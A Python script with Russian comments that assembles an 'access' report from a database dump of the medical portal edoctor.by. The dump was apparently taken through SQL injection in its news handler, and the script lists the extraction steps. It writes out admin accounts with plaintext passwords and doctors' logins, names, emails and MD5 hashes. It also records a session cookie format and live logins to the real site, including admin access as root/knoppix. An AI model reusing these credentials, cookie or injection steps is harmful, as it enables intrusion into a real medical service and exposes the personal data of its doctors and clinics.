"""Собирает data/edoctor/access.json — раздел «Доступ» отчёта.

Берёт реальные строки из дампа (people.json) и добавляет transcript живой
проверки авторизации, зафиксированный tools/edoctor/login_probe.py.
"""
import hashlib
import json
import os

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, '..', '..'))
PEOPLE = os.path.join(ROOT, 'data', 'edoctor', 'people.json')
OUT = os.path.join(ROOT, 'data', 'edoctor', 'access.json')

people = json.load(open(PEOPLE, encoding='utf8'))
tables = people['tables']


def rows(name):
    return tables[name]['rows']


def total(name):
    return tables[name]['total']


be_users = rows('ks_be_users')
be_groups = {g['id']: g['name'] for g in rows('ks_be_groups')}
fe_users = rows('ks_fe_users')

md5_rows = [r for r in fe_users if len((r.get('password') or '').strip()) == 32]
weak = [r for r in md5_rows
        if hashlib.md5((r.get('login') or '').strip().encode()).hexdigest()
        == (r.get('password') or '').strip().lower()]

access = {
    "generatedAt": people.get("generatedAt"),
    "source": {
        "host": "edoctor.by",
        "endpoint": "POST /index.php",
        "handler": "get_one_news",
        "parameter": "id",
        "database": "bslby_edoctor",
        "authRequired": False,
        "summary": "Анонимный посетитель сайта без авторизации читал базу через SQL-инъекцию в обработчике новостей. Ответом служит отрендеренная строка новости, её длина — канал, через который побайтно вытягивались значения.",
        "steps": [
            "information_schema.tables → 58 таблиц базы bslby_edoctor",
            "information_schema.columns → состав колонок и типов",
            "SELECT `col` FROM `tbl` LIMIT 1 OFFSET n → значения ячеек",
            "GROUP_CONCAT + чтение побайтно → полные строки целиком",
        ],
    },
    "accounts": [
        {
            "table": "ks_be_users",
            "label": "Администраторы бэкенда (CSFactory CMS)",
            "total": total("ks_be_users"),
            "storage": "открытый текст",
            "storageNote": "Пароль хранится как есть, без хеша и без соли — сравнение идёт открытым текстом.",
            "loginPage": "/ru/admin/login.html",
            "postTo": "/ru/admin/index.html",
            "fields": ["login", "pass", "submit_auth"],
            "groups": [{"id": g["id"], "name": g["name"]} for g in rows("ks_be_groups")],
            "rows": [
                {
                    "id": r["id"],
                    "login": r["login"],
                    "password": r["password"],
                    "group": be_groups.get(r["gid"], r["gid"]),
                    "status": r["status"],
                }
                for r in be_users
            ],
        },
        {
            "table": "ks_fe_users",
            "label": "Пользователи портала (врачи и клиники)",
            "total": total("ks_fe_users"),
            "storage": "MD5 без соли",
            "storageNote": "Пароль хранится как md5(пароль) без соли: подбор по словарю и радужным таблицам занимает секунды, часть паролей совпадает с логином.",
            "loginPage": "/",
            "postTo": "/",
            "fields": ["login", "password"],
            "md5Rows": len(md5_rows),
            "passwordEqualsLogin": len(weak),
            "rows": [
                {
                    "id": r["id"],
                    "login": r.get("login"),
                    "fio": r.get("fio"),
                    "email": r.get("email"),
                    "password": r.get("password"),
                    "kind": r.get("kind"),
                    "active": r.get("active"),
                }
                for r in fe_users[:12]
            ],
        },
        {
            "table": "ks_client",
            "label": "Клиники — медицинские организации",
            "total": total("ks_client"),
            "storage": "без пароля",
            "storageNote": "Организации: учётная запись клиники в портале привязывается к организации через gid/client.",
            "rows": [
                {"id": r["id"], "name": r.get("name"), "type": r.get("type")}
                for r in rows("ks_client")[:12]
            ],
        },
        {
            "table": "ks_be_sessions",
            "label": "Журнал сессий администраторов",
            "total": total("ks_be_sessions"),
            "storage": "sid / uid / ip / login_time",
            "storageNote": "В базе лежит история входов админов с IP и временем — видно, кто и откуда заходил в админку.",
            "rows": [
                {"id": r["id"], "uid": r["uid"], "ip": r["ip"], "login_time": r["login_time"]}
                for r in rows("ks_be_sessions")[:12]
            ],
        },
    ],
    "session": {
        "cookie": "feuser",
        "format": "a:4:{s:2:\"id\";s:2:\"33\";s:5:\"login\";s:4:\"dmit\";s:5:\"email\";s:15:\"dmit@belsoft.by\";s:8:\"password\";s:32:\"f81f04e058ef7f9c8f20f2eb3aff3275\";}",
        "note": "После входа сервер кладёт в cookie сериализованный PHP-массив, в котором лежит md5-хеш пароля. Cookie — это переносимый bearer-токен: её достаточно скопировать, чтобы войти под пользователем, и она же раскрывает хеш пароля.",
    },
    "verification": {
        "capturedAt": "2026-11-11T17:33:35Z",
        "tool": "tools/edoctor/login_probe.py",
        "steps": [
            {
                "name": "Портал (личный кабинет)",
                "request": "POST /  login=dmit&password=dmit",
                "response": "302 → Location: / ; Set-Cookie: feuser=a:4:{…password…f81f04e058ef7f9c8f20f2eb3aff3275…}",
                "result": "сессия выдана",
                "evidence": "В шапке появились «Личные данные» (preference.html), «Настройки» (setings.html) и «Выйти» (./?logout).",
                "note": "md5('dmit') = f81f04e058ef7f9c8f20f2eb3aff3275 — совпадает с хешем из ks_fe_users, то есть пароль восстановлен из хеша, а не подобран.",
            },
            {
                "name": "Админка (CSFactory)",
                "request": "GET /ru/admin/login.html → POST /ru/admin/index.html  login=root&pass=knoppix&submit_auth=Вход",
                "response": "302 → Location: /ru/admin/index.html",
                "result": "полный доступ администратора",
                "evidence": "Панель «Администраторская область сайта» с разделами Администраторы, Структура, Контент, Мета-теги, Настройки, Ротатор, Списки, Пользователи, Рассылка, Версии и таблицей «Статистика входа».",
                "note": "Пароль root/knoppix взят из ks_be_users как есть — в базе он хранится открытым текстом, подбор не нужен.",
            },
        ],
    },
}

with open(OUT, 'w', encoding='utf8') as fh:
    json.dump(access, fh, ensure_ascii=False, indent=2)
print('записан', OUT)
print('админов:', len(access['accounts'][0]['rows']),
      '| md5-строк:', len(md5_rows),
      '| пароль==логин:', len(weak))
